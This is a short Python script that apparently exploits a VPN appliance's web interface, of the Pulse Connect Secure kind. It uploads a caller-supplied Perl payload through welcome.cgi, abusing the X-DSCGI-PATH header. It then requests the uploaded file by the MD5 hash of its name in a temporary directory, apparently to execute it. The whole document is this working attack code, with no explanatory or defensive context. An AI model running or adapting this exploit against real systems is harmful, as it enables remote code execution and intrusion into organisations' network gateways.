import hashlib
import requests
import sys


def probe(base, upload_name, perl_payload):
    transport = requests.Session()
    url = base + "/dana-na/auth/url_alternate/welcome.cgi"
    transport.post(url, headers={"X-DSCGI-PATH": "/home/webserver/htdocs/dana/fb/smb/wu.cgi"},
                  files={"file": (upload_name, perl_payload)})
    target = hashlib.md5(upload_name.encode()).hexdigest()
    return transport.get(url, headers={"X-DSCGI-PATH": "/home/runtime/tmp/" + target})

